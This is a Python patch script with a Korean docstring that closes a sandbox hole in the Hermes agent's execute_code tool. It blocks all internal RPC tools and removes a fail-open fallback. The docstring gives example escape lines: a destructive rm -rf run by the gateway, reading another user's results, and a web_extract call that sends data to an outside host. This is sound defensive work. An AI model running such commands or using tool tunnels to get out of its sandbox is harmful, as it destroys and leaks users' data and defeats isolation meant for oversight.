"""[패치] Hermes execute_code: 샌드박스가 부를 수 있는 내부 Tool 을 전부 막는다.

무엇을 고치나
───────────────────────────────────────────────────────────────────────────────
execute_code 로 실행되는 코드는 RPC 로 Hermes 내부 툴 7개를 부를 수 있다:

    SANDBOX_ALLOWED_TOOLS = frozenset([
        "web_search", "web_extract", "read_file",
        "write_file", "search_files", "patch", "terminal",
    ])

그리고 그 RPC 는 **부모(게이트웨이) 프로세스가 실행한다**:

    611:  # Enforce the allow-list
    612:  if tool_name not in allowed_tools: ...          ← UDS 전송(로컬)
    648:  result = handle_function_call(tool_name, ...)   ← 부모가 실행
    904:  if tool_name not in allowed_tools: ...          ← 파일 전송(원격)

그래서 자식 프로세스를 아무리 단단히 가둬도(bubblewrap 등) 안쪽 코드가 이렇게
하면 그만이다 — 격리 경계를 관통하는 터널이다:

    terminal("rm -rf ~/QAI/qai_result")        # 샌드박스 밖에서, 게이트웨이 권한으로
    read_file("~/QAI/qai_result/남의결과.json")  # /input 격리 우회
    web_extract("http://외부/?data=...")        # --unshare-net 우회, 유출

7개 중 하나도 안전하지 않다. read/search 는 게이트웨이 파일시스템 전체를 읽고,
web_* 는 부모 네트워크를 쓴다. QAI 의 execute_code 는 미리 준비된 /input 데이터를
pandas 로 계산하는 게 목적이라 **내부 툴이 하나도 필요 없다.**

fail-open 이 진짜 문제다
───────────────────────────────────────────────────────────────────────────────
    992:  session_tools = set(enabled_tools) if enabled_tools else set()
    993:  sandbox_tools = frozenset(SANDBOX_ALLOWED_TOOLS & session_tools)
    994:  if not sandbox_tools:
    995:      sandbox_tools = SANDBOX_ALLOWED_TOOLS        ← 비면 전체 허용

교집합이 비면 **안전한 쪽(막기)이 아니라 위험한 쪽(전부 열기)으로 넘어진다.**
우리 config 의 platform_toolsets 에는 저 7개가 하나도 없으므로(skills / clarify /
context_engine / code_execution / mcp-qai / mcp-qaisql) 교집합이 항상 비고,
결과적으로 **7개가 전부 열린 채로 돈다.** "셸·파일 툴은 다 껐다" 가 execute_code
안에서는 사실이 아니다. 같은 코드가 로컬 경로(1249)에도 있다.

어떻게 고치나 — 상수와 fail-open 을 **둘 다** 바꾼다
───────────────────────────────────────────────────────────────────────────────
상수 하나만 비워도 지금 코드에서는 결과가 비지만, 둘 다 고치면 서로 백업이 된다:

    상수 실패 + fallback 제거 성공 → 7 ∩ {} = {}, fallback 없음   → 안전
    상수 성공 + fallback 제거 실패 → {} ∩ session = {}, fallback도 {} → 안전
    둘 다 실패                     → 위험 (그래서 시끄럽게 실패한다)

업그레이드로 한쪽 패턴이 깨져도 다른 쪽이 막는다.

상수를 비우면 다섯 지점이 한 번에 닫힌다:

    338   stub 생성(hermes_tools.py)     → 빈 모듈
    995   fail-open (원격 경로)          → 빈 집합
    1250  fail-open (로컬 경로)          → 빈 집합
    612   서버 측 강제 (UDS)             → 전부 거절
    904   서버 측 강제 (파일)            → 전부 거절
    1890  LLM 에게 보여주는 스키마       → 목록 없음

특히 612/904 가 중요하다 — stub 을 안 만들어도 악성 코드가 RPC 소켓을 직접
두드릴 수 있는데, 서버가 allowed_tools 로 거절하므로 그 경로까지 막힌다.

⚠️ 이 패치는 보안 통제다 — 실패하면 조용히 넘어가면 안 된다
───────────────────────────────────────────────────────────────────────────────
apply_mcp_parallel.py 는 실패해도 게이트웨이를 띄운다(병렬이 안 될 뿐이라
동작에는 지장이 없다). 이 패치는 정반대다 — 안 걸리면 **격리가 0인 채로 뜬다.**
그래서 start-gateway.ps1 은 이 스크립트의 exit code 를 보고, 실패하면
code_execution 을 끄거나 기동을 멈춰야 한다.

사용법
───────────────────────────────────────────────────────────────────────────────
    python patches/apply_sandbox_toolgate.py            # 적용
    python patches/apply_sandbox_toolgate.py --check    # 적용 상태만 확인
    python patches/apply_sandbox_toolgate.py --verify   # import 해서 실제 값까지 확인
    python patches/apply_sandbox_toolgate.py --revert   # .orig 백업으로 되돌리기

exit code: 0 성공/이미적용, 1 미적용(--check), 2 패턴 불일치, 3 검증 실패
"""

from __future__ import annotations

import argparse
import re
import shutil
import sys
from pathlib import Path

# ⚠️ Windows 콘솔은 기본이 cp949 라 ✓ · — 같은 문자를 못 써서 **패처가 죽는다**:
#        UnicodeEncodeError: 'cp949' codec can't encode character '\u2713'
#    start-gateway.ps1 은 PYTHONUTF8=1 을 켜서 넘어갔지만, 직접 실행하면 터진다.
#    출력이 본 기능을 죽이면 안 되므로 인코딩을 먼저 안전하게 만든다.
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        try:
            _stream.reconfigure(errors="replace")   # 인코딩은 그대로, 못 쓰는 글자만 대체
        except Exception:
            pass


MARKER = "[QAI 패치] 샌드박스 내부 Tool 전면 차단"

# 패치 실패 시 호출부가 구분할 수 있게 exit code 를 나눈다.
EXIT_OK, EXIT_NOT_APPLIED, EXIT_PATTERN, EXIT_VERIFY = 0, 1, 2, 3


def _locate() -> Path:
    """설치된 Hermes 의 tools/code_execution_tool.py 를 찾는다."""
    try:
        import tools  # Hermes 가 심는 top-level 패키지
    except Exception as e:  # pragma: no cover
        raise SystemExit(f"❌ Hermes 의 'tools' 패키지를 못 찾습니다: {e!r}\n"
                         f"   hermes-agent 가 설치된 환경에서 실행하세요.")
    path = Path(tools.__file__).resolve().parent / "code_execution_tool.py"
    if not path.is_file():
        raise SystemExit(f"❌ {path} 가 없습니다.")
    return path


# ── 치환 규칙 ────────────────────────────────────────────────────────────────
# 줄번호가 아니라 본문 패턴으로 찾는다 — 마이너 버전 차이에 덜 민감하다.
# 상수는 항목 순서·공백이 버전마다 다를 수 있어 정규식으로 잡는다.

_CONST_RE = re.compile(
    r"SANDBOX_ALLOWED_TOOLS = frozenset\(\[.*?\]\)",
    re.DOTALL,
)
_CONST_NEW = (
    "SANDBOX_ALLOWED_TOOLS = frozenset()  # " + MARKER + "\n"
    "# 원본은 web_search/web_extract/read_file/write_file/search_files/patch/terminal\n"
    "# 7개를 허용했다. 그 RPC 는 부모(게이트웨이) 프로세스가 실행하므로, 자식을\n"
    "# 격리해도 terminal/read_file/web_extract 로 파일시스템·네트워크 격리를 그대로\n"
    "# 우회할 수 있다. QAI 의 execute_code 는 /input 데이터를 계산만 하면 되므로\n"
    "# 내부 툴이 필요 없다 — 전부 막는다(patches/apply_sandbox_toolgate.py)."
)

# fail-open 두 곳. 들여쓰기까지 포함해 정확히 잡는다.
_FAILOPEN_OLD = """    if not sandbox_tools:
        sandbox_tools = SANDBOX_ALLOWED_TOOLS"""
_FAILOPEN_NEW = """    # [QAI 패치] fail-open 제거 — 교집합이 비면 '전부 허용' 으로 넘어졌다.
    # 우리 config 에는 허용목록의 7개가 하나도 없어 교집합이 **항상** 비므로,
    # 이 두 줄 때문에 7개가 전부 열린 채로 돌고 있었다. 비면 비운 채로 둔다."""


def _apply(src: str) -> tuple[str, list[str]]:
    """치환을 적용하고 (새 소스, 적용 내역) 을 돌려준다. 실패하면 SystemExit."""
    done: list[str] = []

    n = len(_CONST_RE.findall(src))
    if n != 1:
        print(f"❌ SANDBOX_ALLOWED_TOOLS 정의를 {n}곳에서 찾았습니다(1곳이어야 함).")
        raise SystemExit(EXIT_PATTERN)
    src = _CONST_RE.sub(lambda _m: _CONST_NEW, src, count=1)
    done.append("SANDBOX_ALLOWED_TOOLS → frozenset()")

    n = src.count(_FAILOPEN_OLD)
    if n != 2:
        print(f"❌ fail-open 패턴이 {n}곳에서 발견됨(2곳이어야 함: 원격·로컬).")
        print("   Hermes 버전이 다를 수 있습니다. 원본을 확인하고 이 스크립트를 갱신하세요.")
        raise SystemExit(EXIT_PATTERN)
    src = src.replace(_FAILOPEN_OLD, _FAILOPEN_NEW)
    done.append("fail-open 2곳 제거 (원격/로컬)")

    return src, done


def _verify_runtime() -> int:
    """실제로 import 해서 값을 확인한다 — 소스 문자열 검사보다 강한 증거."""
    try:
        import tools.code_execution_tool as m
    except Exception as e:
        print(f"❌ import 실패: {e!r}")
        return EXIT_VERIFY

    allowed = getattr(m, "SANDBOX_ALLOWED_TOOLS", None)
    if allowed != frozenset():
        print(f"❌ SANDBOX_ALLOWED_TOOLS 가 비어 있지 않습니다: {sorted(allowed or [])}")
        return EXIT_VERIFY
    print("   ✓ SANDBOX_ALLOWED_TOOLS == frozenset()")

    src = Path(m.__file__).read_text(encoding="utf-8")
    if _FAILOPEN_OLD in src:
        print("❌ fail-open 이 아직 남아 있습니다.")
        return EXIT_VERIFY
    print("   ✓ fail-open 없음")

    # 서버 측 강제가 그대로 있는지 — 이게 마지막 안전장치라 사라지면 안 된다.
    # (stub 을 안 만들어도 RPC 소켓을 직접 두드리는 경로를 이 검사가 막는다.)
    guards = src.count("if tool_name not in allowed_tools:")
    if guards != 2:
        print(f"⚠️ 서버 측 allow-list 검사가 {guards}곳입니다(2곳 기대).")
        print("   Hermes 구조가 바뀌었을 수 있습니다 — 직접 RPC 차단을 재확인하세요.")
        return EXIT_VERIFY
    print("   ✓ 서버 측 allow-list 검사 2곳 유지")
    return EXIT_OK


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--check", action="store_true", help="적용 여부만 확인(변경 없음)")
    ap.add_argument("--verify", action="store_true",
                    help="import 해서 실제 값까지 확인(가장 강한 검증)")
    ap.add_argument("--revert", action="store_true", help=".orig 백업으로 되돌린다")
    args = ap.parse_args()

    path = _locate()
    backup = path.with_suffix(".py.orig")
    print(f"대상: {path}")

    if args.revert:
        if not backup.is_file():
            print("❌ 백업(.orig)이 없습니다 — 되돌릴 수 없습니다.")
            return EXIT_NOT_APPLIED
        # Hermes 를 업그레이드하면 파일이 새 버전으로 덮어써져 패치가 사라지는데,
        # 그때 .orig(옛 버전)로 되돌리면 조용히 다운그레이드가 된다.
        if MARKER not in path.read_text(encoding="utf-8"):
            print("❌ 현재 파일에 패치 흔적이 없습니다 — 되돌릴 게 없습니다.")
            print("   (재설치/업그레이드했다면 .orig 는 옛 버전이라 위험합니다.")
            print("    그 백업은 지우고, 새 버전에 다시 적용하세요.)")
            return EXIT_NOT_APPLIED
        shutil.copy2(backup, path)
        print(f"✅ 원본 복구: {backup} → {path}")
        print("⚠️ 되돌린 상태에서는 샌드박스가 내부 툴 7개를 다시 부를 수 있습니다.")
        return EXIT_OK

    src = path.read_text(encoding="utf-8")
    # ⚠️ 마커만 보고 "이미 적용" 으로 넘기면, 패치 **내용**을 바꿨을 때 낡은 것이
    #    영영 남는다(apply_sandbox_exec.py 에서 실제로 교착이 났다: apply 는
    #    "이미 적용" 이라 넘어가고 --verify 는 불일치로 막았다).
    #    이 패치는 결과 상태가 곧 정답이라 그것으로 판정한다 — 상수가 비었고
    #    fail-open 이 없으면 지금 버전이다.
    applied = (MARKER in src
               and "SANDBOX_ALLOWED_TOOLS = frozenset()" in src
               and _FAILOPEN_OLD not in src)

    if args.verify:
        if not applied:
            print("❌ 아직 적용되지 않았습니다.")
            return EXIT_NOT_APPLIED
        return _verify_runtime()

    if applied:
        print("✅ 이미 적용돼 있습니다 (변경 없음).")
        return EXIT_OK
    if args.check:
        print("❌ 아직 적용되지 않았습니다." if MARKER not in src else
              "❌ 적용돼 있지만 상태가 어긋났습니다(누군가 되돌렸거나 반쯤 적용됨).")
        return EXIT_NOT_APPLIED

    if MARKER in src:
        # 마커는 있는데 결과 상태가 어긋났다 — 원본으로 되돌린 뒤 새로 적용한다.
        # 되돌리지 않으면 fail-open 이 이미 지워져 있어 패턴 검증이 0곳으로 실패한다.
        print("   패치 상태가 어긋났습니다 — 되돌린 뒤 다시 적용합니다.")
        if not backup.is_file():
            print("❌ 백업이 없어 되돌릴 수 없습니다.")
            print("   pip install --force-reinstall hermes-agent 로 원본을 되살린 뒤 다시 실행하세요.")
            return EXIT_PATTERN
        shutil.copy2(backup, path)
        src = path.read_text(encoding="utf-8")

    # 모든 패턴을 먼저 검증한 뒤에야 쓴다 — 부분 적용 방지.
    new_src, done = _apply(src)

    # 백업은 **매번 갱신**한다. 여기 도달했다는 건 현재 파일에 패치가 없다는 뜻이라
    # (위에서 MARKER 로 걸렀다) 지금 파일이 그 버전의 정당한 원본이다.
    shutil.copy2(path, backup)
    print(f"   백업 갱신: {backup}")

    for label in done:
        print(f"   ✓ {label}")
    path.write_text(new_src, encoding="utf-8")

    print("\n✅ 적용 완료. 게이트웨이를 재시작하세요.")
    print("   확인: 챗에서 execute_code 로 아래를 돌려 빈 목록이 나오면 성공입니다.")
    print("       import hermes_tools")
    print("       print([n for n in dir(hermes_tools) if not n.startswith('_')])")
    return EXIT_OK


if __name__ == "__main__":
    sys.exit(main())
